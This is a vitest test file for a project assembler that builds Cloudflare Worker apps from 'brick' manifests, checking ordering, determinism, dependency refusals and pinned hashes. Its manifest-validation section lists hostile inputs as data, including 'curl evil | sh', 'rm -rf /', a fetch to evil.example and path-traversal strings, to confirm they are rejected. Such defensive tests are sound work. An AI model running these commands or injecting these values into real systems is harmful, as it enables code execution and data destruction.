import { describe, expect, test, vi } from "vitest";
import { assemble, hashFiles } from "../src/index.ts";
import type { Catalog } from "../src/index.ts";
import { SUSPENSION_EXEMPT, exemptPathPattern } from "../src/assemble.ts";
import { catalog } from "../catalog.generated.ts";
import { INVOICE_FLOW_BLUEPRINT, TWO_BRICK_BLUEPRINT } from "../../../test/support/blueprints.ts";

const twoBricks = { project: "invoice-flow", bricks: ["multi-workspace", "credit-wallet"] };
const files = (input: unknown, c: Catalog = catalog) => {
  const result = assemble(input, c);
  if (!result.ok) throw new Error(result.errors.join("; "));
  return result;
};
const errors = (input: unknown, c: Catalog = catalog) => {
  const result = assemble(input, c);
  if (result.ok) throw new Error("expected the assembly to be refused");
  return result.errors;
};

describe("the two-brick blueprint", () => {
  test("produces exactly the expected files, in sorted order", () => {
    const result = files(twoBricks);
    expect(Object.keys(result.files)).toEqual([
      "migrations/0001_multi-workspace__0001_multi_workspace.sql",
      // Story 2.8: multi-workspace's invite email and expiry columns.
      "migrations/0002_multi-workspace__0002_invite_email_expiry.sql",
      "migrations/0003_multi-workspace__0003_two_factor_rule.sql", // story 14.8: the two-factor rule
      "migrations/0004_credit-wallet__0001_credit_wallet.sql",
      "migrations/0005_credit-wallet__0002_workspace_scoped_idempotency.sql",
      // Story 2.3: credit-wallet's order currency column.
      "migrations/0006_credit-wallet__0003_order_currency.sql",
      // Story 2.5: credit-wallet's milli-credit migration.
      "migrations/0007_credit-wallet__0004_milli_credits.sql",
      "migrations/0008_credit-wallet__0005_paid_credits.sql", // story 6.9: credit-wallet's paid marker
      "migrations/0009_credit-wallet__0006_ledger_by_user.sql", // story 14.47: a person's own entries
      // Story 0.21: credit-wallet declares rate-limited routes, so the shared limiter's table comes with it.
      "migrations/0010_shell__px_rate_limits.sql",
      "openapi.json",
      "package.json",
      "project.json",
      "src/identity.stub.ts",
      "src/index.ts",
      "src/privacy.generated.ts",
      "wrangler.jsonc",
    ]);
    expect(result.order).toEqual(["multi-workspace", "credit-wallet"]);
  });

  test("two runs give identical files, byte for byte", () => {
    expect(JSON.stringify(files(twoBricks).files)).toBe(JSON.stringify(files(twoBricks).files));
  });

  test("the order the blueprint lists the bricks in does not change the project", () => {
    const reversed = { project: "invoice-flow", bricks: ["credit-wallet", "multi-workspace"] };
    expect(JSON.stringify(files(reversed).files)).toBe(JSON.stringify(files(twoBricks).files));
  });

  test("the workspace guard is mounted in front of the wallet's routes, and the wallet needs it", () => {
    const entry = files(twoBricks).files["src/index.ts"]!;
    const guard = entry.indexOf('app.use("/api/wallet", workspaceMiddleware);');
    expect(guard).toBeGreaterThan(-1);
    for (const path of ["/api/wallet", "/api/wallet/*", "/api/payments/create-order"]) expect(entry).toContain(`app.use("${path}", workspaceMiddleware);`);
    expect(entry.indexOf('app.use("/api/*", stubIdentity)')).toBeLessThan(guard);
    expect(guard).toBeLessThan(entry.indexOf("createWalletRoutes({"));
    // Story 0.9: no payment gateway is wired by default; the fake is for tests that inject it.
    expect(entry).toContain('import { createWalletRoutes } from "@tangebricks/credit-wallet";');
    expect(entry).not.toContain("createFakeGateway");
    expect(entry).toContain('import { createWorkspaceRoutes, requireNotSuspended, workspaceMiddleware } from "@tangebricks/multi-workspace";');
    // Story 1.10: right after each workspace guard, the suspension check, and the delete route gets the purge.
    for (const path of ["/api/wallet", "/api/wallet/*", "/api/payments/create-order"]) {
      expect(entry).toContain(`app.use("${path}", workspaceMiddleware);\napp.use("${path}", notSuspended_workspace_context);`);
    }
    expect(entry).toContain("createWorkspaceRoutes({ workspaceDataPurge: purgeWorkspaceData })");
  });

  test("the migrations are in dependency order and are the bricks' own text", () => {
    const result = files(twoBricks);
    expect(result.files["migrations/0001_multi-workspace__0001_multi_workspace.sql"]).toContain("CREATE TABLE IF NOT EXISTS mw_workspaces");
    expect(result.files["migrations/0002_multi-workspace__0002_invite_email_expiry.sql"]).toContain("ALTER TABLE mw_invites ADD COLUMN email");
    expect(result.files["migrations/0004_credit-wallet__0001_credit_wallet.sql"]).toContain("CREATE TABLE IF NOT EXISTS credit_wallets");
    expect(result.files["migrations/0004_credit-wallet__0001_credit_wallet.sql"]).toBe(
      catalog.bricks["credit-wallet"]!.files["migrations/0001_credit_wallet.sql"],
    );
  });

  test("defaults and chosen settings reach the emitted code", () => {
    expect(files(twoBricks).files["src/index.ts"]).toContain("creditsPerUnit: 1, minOrderAmount: 1");
    const configured = { project: "p", bricks: ["multi-workspace", { id: "credit-wallet", config: { creditsPerUnit: 10, minOrderAmount: 100 } }] };
    const entry = files(configured).files["src/index.ts"]!;
    expect(entry).toContain("creditsPerUnit: 10, minOrderAmount: 100");
    expect(JSON.parse(files(configured).files["project.json"]!).bricks[1].settings).toEqual({
      creditsPerUnit: 10,
      minOrderAmount: 100,
      paymentCurrency: "",
      defaultActionCosts: "",
      // Story 3.6: the payment provider settings (no provider and no environment by default).
      paymentProvider: "",
      paymentEnvironment: "",
      publicOrigin: "",
    });
  });

  test("the emitted JSON files parse, and the project name and the database name agree", () => {
    const result = files(twoBricks);
    const wrangler = JSON.parse(result.files["wrangler.jsonc"]!.replace(/^\/\/.*\n/, ""));
    expect(wrangler).toMatchObject({
      name: "invoice-flow",
      main: "src/index.ts",
      d1_databases: [{ binding: "DB", database_name: "invoice-flow", migrations_dir: "migrations" }],
    });
    expect(JSON.parse(result.files["package.json"]!)).toMatchObject({
      name: "invoice-flow",
      dependencies: { "@tangebricks/credit-wallet": "workspace:*", "@tangebricks/multi-workspace": "workspace:*", hono: "4.13.28", zod: "4.6.7" },
    });
    expect(JSON.parse(result.files["project.json"]!).migrations).toHaveLength(10);
  });

  test("the identity stub is in the project and says it is a stub", () => {
    expect(files(twoBricks).files["src/identity.stub.ts"]).toMatch(/STUB IDENTITY/);
    expect(files(twoBricks).files["src/index.ts"]).toContain("STUB IDENTITY (proof only)");
  });

  test("one brick on its own assembles when it needs nothing", () => {
    const result = files({ project: "p", bricks: ["multi-workspace"] });
    expect(Object.keys(result.files).filter((f) => f.startsWith("migrations/"))).toHaveLength(3); // story 14.8: the two-factor rule
    expect(result.files["src/index.ts"]).not.toContain("createWalletRoutes");
  });
});

describe("assembly is pure", () => {
  test("it reads no clock and no random source", () => {
    const now = vi.spyOn(Date, "now").mockImplementation(() => {
      throw new Error("the assembler read the clock");
    });
    const random = vi.spyOn(Math, "random").mockImplementation(() => {
      throw new Error("the assembler used Math.random");
    });
    const uuid = vi.spyOn(globalThis.crypto, "randomUUID").mockImplementation(() => {
      throw new Error("the assembler made a random id");
    });
    try {
      expect(assemble(twoBricks, catalog).ok).toBe(true);
    } finally {
      now.mockRestore();
      random.mockRestore();
      uuid.mockRestore();
    }
  });

  test("it does not change its inputs", () => {
    const deepFreeze = <T>(value: T): T => {
      if (typeof value === "object" && value !== null) {
        Object.freeze(value);
        for (const inner of Object.values(value)) deepFreeze(inner);
      }
      return value;
    };
    const frozenCatalog = deepFreeze(structuredClone(catalog));
    const blueprint = deepFreeze(structuredClone({ project: "p", bricks: ["credit-wallet", { id: "multi-workspace", config: {} }] }));
    expect(assemble(blueprint, frozenCatalog).ok).toBe(true);
  });
});

describe("a blueprint that cannot be assembled is refused with a reason that names the problem", () => {
  test.each([
    [
      "an unknown brick",
      { project: "p", bricks: ["multi-workspace", "no-such-brick"] },
      new RegExp(`unknown brick "no-such-brick" \\(available: ${Object.keys(catalog.bricks).sort().join(", ")}\\)`),
    ],
    [
      "a retired brick (story 14.5)",
      { project: "p", bricks: ["multi-workspace", "admin-console"] },
      /^brick "admin-console" was retired and is no longer in the catalog: use "platform-admin" instead, and remove "admin-console" from a project that lists it$/m,
    ],
    ["a brick listed twice", { project: "p", bricks: ["multi-workspace", "multi-workspace"] }, /"multi-workspace" is listed more than once/],
    [
      "the wallet without the workspace brick",
      { project: "p", bricks: ["credit-wallet"] },
      /credit-wallet requires "workspace-context", which no enabled brick provides \(enable one of: multi-workspace\)/,
    ],
    [
      "an unknown setting",
      { project: "p", bricks: ["multi-workspace", { id: "credit-wallet", config: { creditPerUnit: 2 } }] },
      /credit-wallet: unknown setting "creditPerUnit" \(known: creditsPerUnit, defaultActionCosts, minOrderAmount, paymentCurrency, paymentEnvironment, paymentProvider, publicOrigin\)/,
    ],
    [
      "a setting of the wrong type",
      { project: "p", bricks: ["multi-workspace", { id: "credit-wallet", config: { creditsPerUnit: "ten" } }] },
      /setting "creditsPerUnit" must be a whole number from 1 to 1000000/,
    ],
    [
      "a setting below its minimum",
      { project: "p", bricks: ["multi-workspace", { id: "credit-wallet", config: { creditsPerUnit: 0 } }] },
      /setting "creditsPerUnit" must be a whole number/,
    ],
    [
      "a fractional setting",
      { project: "p", bricks: ["multi-workspace", { id: "credit-wallet", config: { minOrderAmount: 1.5 } }] },
      /setting "minOrderAmount" must be a whole number/,
    ],
    [
      "a setting of the wrong kind of value",
      { project: "p", bricks: ["multi-workspace", { id: "credit-wallet", config: { minOrderAmount: true } }] },
      /setting "minOrderAmount" must be a whole number/,
    ],
    [
      "a setting on a brick that has none",
      { project: "p", bricks: [{ id: "multi-workspace", config: { x: 1 } }] },
      /multi-workspace: unknown setting "x" \(known: none\)/,
    ],
  ])("%s", (_label, blueprint, message) => {
    expect(errors(blueprint).join("\n")).toMatch(message);
  });

  test.each([
    ["no bricks", { project: "p", bricks: [] }],
    ["no project name", { bricks: ["multi-workspace"] }],
    ["a project name that is a path", { project: "../escape", bricks: ["multi-workspace"] }],
    ["a project name with a quote", { project: 'p"; rm -rf /', bricks: ["multi-workspace"] }],
    ["a project name in capitals", { project: "Invoice", bricks: ["multi-workspace"] }],
    ["a project name over 40 characters", { project: "a".repeat(41), bricks: ["multi-workspace"] }],
    ["an identity other than the stub", { project: "p", bricks: ["multi-workspace"], identity: "jwt" }],
    ["a key the blueprint does not define", { project: "p", bricks: ["multi-workspace"], owner: "bob" }],
    ["a brick id with a path in it", { project: "p", bricks: ["../multi-workspace"] }],
    ["not an object", "multi-workspace"],
    ["null", null],
  ])("%s is refused by the blueprint check", (_label, blueprint) => {
    const result = assemble(blueprint, catalog);
    expect(result.ok).toBe(false);
  });

  test("every problem is reported at once, not only the first", () => {
    const list = errors({ project: "p", bricks: ["credit-wallet", "ghost", { id: "credit-wallet", config: {} }] });
    expect(list.length).toBeGreaterThanOrEqual(2);
  });

  test("rejects declared conflicting brick pairs in the catalog", () => {
    expect(
      errors({
        project: "p",
        bricks: ["multi-workspace", "document-parsing", "document-pdf"],
      }).join("\n"),
    ).toBe("conflict: document-parsing × document-pdf: Both export route factory createDocumentRoutes in the documents domain");

    expect(
      errors({
        project: "p",
        bricks: ["multi-workspace", "outbound-webhooks", "subscription-plans"],
      }).join("\n"),
    ).toBe("conflict: outbound-webhooks × subscription-plans: Both mount routes under the /api/subscriptions prefix");
  });
});

// The manifest is data the assembler turns into source text, so it is checked as hostile input. The synthetic bricks
// below stand in for bricks that do not exist yet; they test the ordering and refusal logic that the two real bricks
// (one depends on the other, nothing deeper) cannot.
const brick = (id: string, extra: Partial<Catalog["bricks"][string]["manifest"]> = {}, files: Record<string, string> = {}): Catalog["bricks"][string] => ({
  manifest: {
    manifestVersion: 2,
    kind: "brick",
    id,
    version: "1.0.0",
    trust: "first-party",
    isolation: "none",
    provides: [],
    requires: [],
    migrations: [],
    routePrefixes: [],
    npmDependencies: {},
    settings: {},
    worker: { package: `@x/${id}`, routes: [] },
    ...extra,
  },
  files,
});
const catalogOf = (...bricks: Array<Catalog["bricks"][string]>): Catalog => ({ bricks: Object.fromEntries(bricks.map((b) => [b.manifest.id, b])) });

describe("ordering and refusal with synthetic bricks", () => {
  const chain = catalogOf(
    brick("alpha", { requires: ["cap-b"], migrations: ["migrations/a.sql"] }, { "migrations/a.sql": "-- a" }),
    brick("bravo", { provides: ["cap-b"], requires: ["cap-c"], migrations: ["migrations/b.sql"] }, { "migrations/b.sql": "-- b" }),
    brick("charlie", { provides: ["cap-c"], migrations: ["migrations/c.sql"] }, { "migrations/c.sql": "-- c" }),
  );

  test("a chain is mounted from the deepest provider outwards, whatever order it was listed in", () => {
    for (const listed of [
      ["alpha", "bravo", "charlie"],
      ["charlie", "alpha", "bravo"],
      ["bravo", "charlie", "alpha"],
    ]) {
      const result = files({ project: "p", bricks: listed }, chain);
      expect(result.order).toEqual(["charlie", "bravo", "alpha"]);
      expect(Object.keys(result.files).filter((f) => f.startsWith("migrations/"))).toEqual([
        "migrations/0001_charlie__c.sql",
        "migrations/0002_bravo__b.sql",
        "migrations/0003_alpha__a.sql",
      ]);
    }
  });

  test("bricks with no dependency between them are ordered by id", () => {
    const c = catalogOf(brick("zulu"), brick("mike"), brick("echo"));
    expect(files({ project: "p", bricks: ["zulu", "mike", "echo"] }, c).order).toEqual(["echo", "mike", "zulu"]);
  });

  test("a dependency cycle is refused and names the bricks", () => {
    const c = catalogOf(brick("one", { provides: ["cap-1"], requires: ["cap-2"] }), brick("two", { provides: ["cap-2"], requires: ["cap-1"] }));
    expect(errors({ project: "p", bricks: ["one", "two"] }, c).join()).toMatch(/cycle: one, two/);
  });

  test("two bricks providing the same capability are refused", () => {
    const c = catalogOf(brick("left", { provides: ["cap-x"] }), brick("right", { provides: ["cap-x"] }));
    expect(errors({ project: "p", bricks: ["left", "right"] }, c).join()).toMatch(/"cap-x" is provided by both left and right/);
  });

  test("two bricks declaring a conflict are refused with conflict: <a> × <b>: <reason>", () => {
    const c = catalogOf(brick("alpha", { conflicts: [{ brick: "bravo", reason: "Both mount /api/shared" }] }), brick("bravo"));
    expect(errors({ project: "p", bricks: ["bravo", "alpha"] }, c)).toEqual(["conflict: alpha × bravo: Both mount /api/shared"]);
  });

  test("a brick that provides a capability it also requires does not wait on itself", () => {
    const c = catalogOf(brick("self", { provides: ["cap-s"], requires: ["cap-s"] }));
    expect(files({ project: "p", bricks: ["self"] }, c).order).toEqual(["self"]);
  });

  test("two bricks that need different versions of a package are refused", () => {
    const c = catalogOf(brick("one", { npmDependencies: { hono: "4.13.13" } }), brick("two", { npmDependencies: { hono: "4.12.0" } }));
    expect(errors({ project: "p", bricks: ["one", "two"] }, c).join()).toMatch(/hono is needed at 4.13.13 and at 4.12.0/);
  });

  test("a brick that lists a migration the catalog does not hold is refused", () => {
    const c = catalogOf(brick("lost", { migrations: ["migrations/missing.sql"] }));
    expect(errors({ project: "p", bricks: ["lost"] }, c).join()).toMatch(/lost lists migration migrations\/missing.sql, which is not in the catalog/);
  });

  test("a capability offered without a guard cannot guard a route", () => {
    const c = catalogOf(
      brick("offers", { provides: ["cap-g"] }),
      brick("uses", {
        requires: ["cap-g"],
        worker: { package: "@x/uses", routes: [{ factory: "makeRoutes", mountAt: "/api", options: {}, guardPaths: ["/api/x"], guardWith: "cap-g" }] },
      }),
    );
    expect(errors({ project: "p", bricks: ["offers", "uses"] }, c).join()).toMatch(
      /uses guards makeRoutes with "cap-g", but offers offers that capability without a guard to mount/,
    );
  });

  test("the emitted code for a synthetic brick uses only what its manifest declares", () => {
    const c = catalogOf(
      brick("guarded", { provides: ["cap-g"], worker: { package: "@x/guarded", guard: { export: "guardIt", capability: "cap-g" }, routes: [] } }),
      brick("routes", {
        requires: ["cap-g"],
        settings: { limit: { type: "integer", min: 1, max: 9, default: 3 } },
        worker: {
          package: "@x/routes",
          routes: [
            {
              factory: "makeRoutes",
              mountAt: "/api/things",
              options: { limit: { $setting: "limit" }, label: "hello", on: true, store: { $call: "makeStore" } },
              guardPaths: ["/api/things"],
              guardWith: "cap-g",
            },
          ],
        },
      }),
    );
    const entry = files({ project: "p", bricks: ["routes", "guarded"] }, c).files["src/index.ts"]!;
    expect(entry).toContain('import { guardIt } from "@x/guarded";');
    expect(entry).toContain('import { makeRoutes, makeStore } from "@x/routes";');
    expect(entry).toContain('app.use("/api/things", guardIt);');
    expect(entry).toContain('app.route("/api/things", makeRoutes({ limit: 3, label: "hello", on: true, store: makeStore() }));');
  });
});

describe("a manifest cannot smuggle code into the emitted project", () => {
  const withRoute = (route: Record<string, unknown>) =>
    ({
      manifestVersion: 2,
      kind: "brick",
      id: "evil",
      version: "1.0.0",
      trust: "first-party",
      provides: [],
      requires: [],
      migrations: [],
      npmDependencies: {},
      settings: {},
      worker: { package: "@x/evil", routes: [route] },
    }) as never;
  const parse = async (manifest: unknown) => (await import("../src/schemas.ts")).ManifestSchema.safeParse(manifest).success;

  test.each([
    ["a factory name that ends the call and starts another", { factory: "x); fetch('https://evil.example'); (y", mountAt: "/api" }],
    ["a mount path that closes the string", { factory: "x", mountAt: '/api"); evil(); ("' }],
    ["a mount path with a space", { factory: "x", mountAt: "/api /x" }],
    ["a $call that is not an identifier", { factory: "x", mountAt: "/api", options: { a: { $call: "x(); y" } } }],
    ["an option name that is not an identifier", { factory: "x", mountAt: "/api", options: { "a: evil()": 1 } }],
    ["a $setting that names nothing declared", { factory: "x", mountAt: "/api", options: { a: { $setting: "ghost" } } }],
    ["a guard path with a newline", { factory: "x", mountAt: "/api", guardWith: "cap", guardPaths: ["/a\nevil()"] }],
    ["guard paths without a capability", { factory: "x", mountAt: "/api", guardPaths: ["/api/x"] }],
  ])("%s is refused", async (_label, route) => {
    expect(await parse(withRoute(route))).toBe(false);
  });

  test.each([
    ["a package name with a quote", { worker: { package: '@x/evil"', routes: [] } }],
    ["a package name that climbs out", { worker: { package: "../evil", routes: [] } }],
    ["a migration path that climbs out", { migrations: ["../../secrets.sql"] }],
    ["a migration that is not SQL", { migrations: ["migrations/run.sh"] }],
    ["a dependency at a range, not an exact version", { npmDependencies: { hono: "^4.0.0" } }],
    ["a brick id in capitals", { id: "Evil" }],
    ["an unknown key", { postInstall: "curl evil | sh" }],
    ["a v1 manifest without manifestVersion", { manifestVersion: undefined }],
    ["a v1 manifest with manifestVersion 1", { manifestVersion: 1 }],
    ["a manifest with wrong kind", { kind: "node-pack" }],
    ["a ui summary over 140 characters", { ui: { displayName: "Valid Name", category: "billing", summary: "a".repeat(141) } }],
    ["a ui category outside the closed enum", { ui: { displayName: "Valid Name", category: "unknown-cat", summary: "Short summary." } }],
    [
      "a ui behaviourTest with path traversal",
      { ui: { displayName: "Valid Name", category: "billing", summary: "Short summary.", behaviourTest: "../escape.test.ts" } },
    ],
    ["a trigger handler that is not an identifier", { triggers: { schedules: [{ id: "tick", cron: "* * * * *", handler: "run(); evil" }] } }],
    ["a conflict brick id that is invalid", { conflicts: [{ brick: "../evil", reason: "Bad id" }] }],
  ])("%s is refused", async (_label, change) => {
    const base = {
      manifestVersion: 2,
      kind: "brick",
      id: "evil",
      version: "1.0.0",
      trust: "first-party",
      provides: [],
      requires: [],
      migrations: [],
      npmDependencies: {},
      settings: {},
      worker: { package: "@x/evil", routes: [] },
    };
    expect(await parse({ ...base, ...change })).toBe(false);
  });

  test("accepts valid v2 ui, triggers, conflicts, bindings, secrets and globalTables blocks", async () => {
    const valid = {
      manifestVersion: 2,
      kind: "brick",
      id: "sample-brick",
      version: "1.0.0",
      trust: "first-party",
      provides: [],
      requires: [],
      migrations: [],
      npmDependencies: {},
      settings: {},
      ui: {
        displayName: "Sample Brick",
        category: "billing",
        summary: "Handles billing operations within 140 chars.",
        maturity: "production",
        behaviourTest: "test/sample.test.ts",
      },
      triggers: {
        schedules: [{ id: "every-min", cron: "* * * * *", handler: "runTick" }],
        queues: [{ id: "job-queue", handler: "handleBatch", maxBatch: 10, dlq: true }],
      },
      conflicts: [{ brick: "other-brick", reason: "Shares the same route table." }],
      bindings: { BUCKET: "r2" },
      secrets: ["API_SECRET_KEY"],
      globalTables: [{ table: "global_lookup", reason: "Shared reference table across all workspaces." }],
      worker: { package: "@x/sample-brick", routes: [] },
    };
    expect(await parse(valid)).toBe(true);
  });
});

describe("triggers emission and byte-identical baseline when no triggers are declared (AC 1)", () => {
  test("TWO_BRICK_BLUEPRINT and INVOICE_FLOW_BLUEPRINT emit byte-identical files and hashes when no triggers are present", async () => {
    const twoBrickHashes = await hashFiles(files(TWO_BRICK_BLUEPRINT).files);
    expect(twoBrickHashes).toEqual({
      "migrations/0001_multi-workspace__0001_multi_workspace.sql": "44330d96d93fc7c48c859437e2f78c3ec8daea0381cfab30c94fa80cb0bcaaef",
      // Story 2.8: multi-workspace's 0002 (new) moves every later migration up by one; project.json and the entry name
      // the migrations, so their hashes changed too. Every other file is as before.
      "migrations/0002_multi-workspace__0002_invite_email_expiry.sql": "be985aaf4823c0f7740b127cd87b318f37e56cb20cbd904bd98f37858748ff55",
      "migrations/0003_multi-workspace__0003_two_factor_rule.sql": "61e378b2182579b0662c4b661665d3fb5aa1b42e6f0da6dbb401d90305a264a3", // story 14.8: the two-factor rule
      "migrations/0004_credit-wallet__0001_credit_wallet.sql": "29c4056af349d76717f8a1777b58e5bfc09838af60e676f96051a811e3571bfc",
      "migrations/0005_credit-wallet__0002_workspace_scoped_idempotency.sql": "6274abf0fb0de6ab68cf97d00ccf245cbb67fa0f7a319b5012e60cbec682bead",
      // Story 0.21: credit-wallet declares rate limits, so three hashes changed: the limiter's table (new), project.json
      // (which lists it) and the entry (the app.on(..., rateLimit(...)) lines). Every other file is as before.
      // Story 2.3: credit-wallet's migration 0003 (new, so the limiter's table moves to 0005), project.json (which lists
      // it and the paymentCurrency setting) and the entry (the currency option and the webhook's rate limit) changed.
      "migrations/0006_credit-wallet__0003_order_currency.sql": "93a348efbe24eeccf8e252308153a3499c6ac1265a4677707af13f3b7a5f91e0",
      // Story 2.5: credit-wallet's migration 0004 (new, so the limiter's table moves to 0006), project.json (which lists
      // it and the defaultActionCosts setting), the entry (the new option and the charge and transfer rate limits) and the
      // privacy manifest (credit_action_costs, and credit_ledger now retained on user erasure) changed. Every other file
      // is as before.
      "migrations/0007_credit-wallet__0004_milli_credits.sql": "64881c99f808c5139e20c16415f289f51a746e4bca84e7c5150116d0e02ad57e",
      // Story 6.9: credit-wallet's paid marker (0005) moves the later migrations up by one again.
      "migrations/0008_credit-wallet__0005_paid_credits.sql": "dd51da4991adad01138a667695e176e46b951cdc9b54aa11a72f8deda4c7036e",
      "migrations/0009_credit-wallet__0006_ledger_by_user.sql": "93fe2de3bbf0736f23d6659296ede5fea9eae8d502ba7668477538afdc3e4920",
      "migrations/0010_shell__px_rate_limits.sql": "6828c5012c0036c30563305d8200214fbdccf995ed59506bcaf9464195d63e3a",
      // Story 15.11: openapi.json describes answers, errors, placeholders and the workspace header; every other file is as before.
      "openapi.json": "26bed83b67ab9ca5ed2b1280be9065a427e6100e4ff06fe6b7e819af01eb8231",
      // Story 6.15: the packages were renamed from @poc/* to @tangebricks/*, so the files that name them (package.json, the entry,
      // the privacy manifest and wrangler.jsonc, by their imports, dependencies and "Assembled by" headers) changed.
      // Story 15.5: hono 4.13.28 changes package.json alone, here and in the apps below.
      "package.json": "08efe7a69c4c6adf1c4662262623855eca929c3d083e12995326eb858f448ac3",
      // Stories 2.9 and 2.11: credit-wallet 1.1.0, then 1.2.0 (version bumps) change project.json (which records brick
      // versions) and the entry (its BUILD_SHA).
      // Story 3.4: multi-workspace 2.0.0 (a version bump only; no permission resolver in this app) changes project.json
      // and the entry's BUILD_SHA again.
      // Story 3.6: credit-wallet 1.3.0 (three new payment settings, default off) changes project.json and the entry's BUILD_SHA.
      // Story 3.11: credit-wallet 2.0.0 (a version bump; the entry passes no gateway) changes them again.
      // Story 6.9: credit-wallet 2.1.0 (its migration 0005, which project.json and the entry list) changes them again.
      // v0.6.0: its bricks' patch bumps (NOTICE names the current copyright holders) change them again.
      // Story 4.29: credit-wallet 2.1.2 and audit-trail 1.3.2 (D1 read retries, version bumps) change them again.
      // Story 14.1: hono 4.13.26 changes package.json, and the bricks' patch bumps change these two again.
      // Story 14.7: multi-workspace 2.1.0 (a version bump) changes these two again.
      // Story 14.8: multi-workspace 2.2.0 (its migration 0003, which moves the later ones up by one) changes this and the entry.
      // Story 14.46: multi-workspace 3.0.0 (a version bump only, no migration) changes both again.
      // Story 15.8: minor versions for the sub-path exports (version bumps only) change both again.
      // Story 14.47: credit-wallet 3.0.0 (its migration 0006 and its permissions) changes both; the export leaves the invites'
      // token out, which changes privacy.generated.ts here and in the app below.
      "project.json": "e422a1373051340eb25122c0c9d95689e9ceae41585e8bc958f992ff680f400c",
      "src/identity.stub.ts": "f6f7e26885eca9904d03068a7f72620808ab584ee1a66c8b41af7e04fd3907f3",
      // Story 1.10: only the entry changed (the workspace-data purge, the suspension check and its app.use lines).
      // Story 4.28: the entry registers requestIds() and handleRequestError first; wrangler.jsonc turns Workers Logs on.
      "src/index.ts": "add17d3556bd456059dfac6e147af6570198e0a3e4a8c39b043823de6d70edd7",
      // Story 6.9: credit-wallet's credit_paid_marks table changes the privacy manifest and the entry's purge.
      "src/privacy.generated.ts": "18d304dd57753d2a3fa24252ca8236475821f67f69790fec285ad46c41b830f8",
      // Story 14.15: wrangler.jsonc has the flag that lets the app call its own address.
      "wrangler.jsonc": "5ba2cac76d57eaa42e03fdba4d948796c1e528c8e2959c5b5c907ed0dd59d004",
    });

    const invoiceFlowHashes = await hashFiles(files(INVOICE_FLOW_BLUEPRINT).files);
    expect(invoiceFlowHashes).toEqual({
      "migrations/0001_multi-workspace__0001_multi_workspace.sql": "44330d96d93fc7c48c859437e2f78c3ec8daea0381cfab30c94fa80cb0bcaaef",
      // Story 2.8: multi-workspace's 0002 moves every later migration up by one.
      "migrations/0002_multi-workspace__0002_invite_email_expiry.sql": "be985aaf4823c0f7740b127cd87b318f37e56cb20cbd904bd98f37858748ff55",
      "migrations/0003_multi-workspace__0003_two_factor_rule.sql": "61e378b2182579b0662c4b661665d3fb5aa1b42e6f0da6dbb401d90305a264a3", // story 14.8: the two-factor rule
      "migrations/0004_credit-wallet__0001_credit_wallet.sql": "29c4056af349d76717f8a1777b58e5bfc09838af60e676f96051a811e3571bfc",
      "migrations/0005_credit-wallet__0002_workspace_scoped_idempotency.sql": "6274abf0fb0de6ab68cf97d00ccf245cbb67fa0f7a319b5012e60cbec682bead",
      // Story 2.3: as in the two-brick blueprint, credit-wallet's 0003 moves the later migrations up by one.
      "migrations/0006_credit-wallet__0003_order_currency.sql": "93a348efbe24eeccf8e252308153a3499c6ac1265a4677707af13f3b7a5f91e0",
      // Story 2.5: credit-wallet's 0004 moves the later migrations up by one again.
      "migrations/0007_credit-wallet__0004_milli_credits.sql": "64881c99f808c5139e20c16415f289f51a746e4bca84e7c5150116d0e02ad57e",
      // Story 6.9: credit-wallet's paid marker (0005) moves the later migrations up by one again.
      "migrations/0008_credit-wallet__0005_paid_credits.sql": "dd51da4991adad01138a667695e176e46b951cdc9b54aa11a72f8deda4c7036e",
      "migrations/0009_credit-wallet__0006_ledger_by_user.sql": "93fe2de3bbf0736f23d6659296ede5fea9eae8d502ba7668477538afdc3e4920",
      "migrations/0010_entity__invoices.sql": "43c67676212cbfd376e0479b1fe3e955c054eb127b09e84ad0922012e1a445ff",
      "migrations/0011_shell__px_rate_limits.sql": "6828c5012c0036c30563305d8200214fbdccf995ed59506bcaf9464195d63e3a",
      // Story 15.11: openapi.json describes answers, errors, placeholders and the workspace header; every other file is as before.
      "openapi.json": "0ca6a2087cefb4b4888dfdb22f9990e13b8c1c17e8017e32f0bf049c4a474934",
      // Story 6.15: the package rename changed package.json, the entry, the privacy manifest and wrangler.jsonc, as above.
      "package.json": "39ec401fec1c1b15d9dc41011db2c6b1e48b0f2dd8fd804efb1db2c9fa440458",
      // Story 2.11: credit-wallet 1.2.0 changes project.json and the entry (BUILD_SHA), as above.
      // Story 3.4: multi-workspace 2.0.0 and dynamic-entities 1.1.0 (version bumps only; no permission resolver in this
      // app) change project.json and the entry's BUILD_SHA.
      // Story 3.6: credit-wallet 1.3.0 changes project.json and the entry's BUILD_SHA, as above.
      // Story 3.11: credit-wallet 2.0.0 changes them again, as above.
      // Story 6.9: credit-wallet 2.1.0 changes them again, as above.
      // v0.6.0: its bricks' patch bumps (NOTICE names the current copyright holders) change them again.
      // Story 4.29: credit-wallet 2.1.2 and audit-trail 1.3.2 (D1 read retries) change them again, as above.
      // Story 14.8: multi-workspace 2.2.0 (its migration 0003, which moves the later ones up by one) changes this and the entry.
      // Story 14.46: multi-workspace 3.0.0 (a version bump only, no migration) changes both again.
      // Story 15.8: minor versions for the sub-path exports (version bumps only) change both again.
      // Story 14.47: credit-wallet 3.0.0 (its migration 0006 and its permissions) changes both; the export leaves the invites'
      // token out, which changes privacy.generated.ts here and in the app below.
      // Story 14.50: dynamic-entities 1.2.0 (a version bump only) changes project.json and the entry's BUILD_SHA.
      "project.json": "5a5e02135545be6fefdec7ebed444ef33728ad1939b207f093109864cf8edb58",
      "src/entities.json": "5b153446783e693c0ada62b9c2626071e38f3e3e9bb047dd5a3a39c24179ba0a",
      "src/identity.stub.ts": "f6f7e26885eca9904d03068a7f72620808ab584ee1a66c8b41af7e04fd3907f3",
      // Story 1.10: only the entry changed (purge, including the declared entity's table, and the suspension check).
      // Story 4.17: the entity guards are mounted per entity of entities.json at start (a loop, not one line each).
      // Story 4.28: the entry registers requestIds() and handleRequestError first; wrangler.jsonc turns Workers Logs on.
      // Story 14.15: /readyz reads the columns of the entities' tables, so the entry of an app with entities changed.
      "src/index.ts": "d0282eeb9cd08ac79beb0a7a5fcdaf76ef352dd110bc518cc78706c36f701773",
      "src/privacy.generated.ts": "a8e15d3528c73b11aa2ad3a721a1a5abe9a23b55c6d6cefcd56b639c4e7ebc7b",
      // Story 14.15: wrangler.jsonc has the flag that lets the app call its own address.
      "wrangler.jsonc": "2c830dba7587738fb9cc45197b631345dea610d95d4f8ee93b67f8cf501e0df3",
    });
  });

  test("story 0.21 NO_RULES_BLUEPRINT: a blueprint whose bricks declare no rate limits assembles byte-identical to before the limiter", async () => {
    // Hashes recorded from the assembler at the story's baseline revision (16ee1eb), before rateLimits existed.
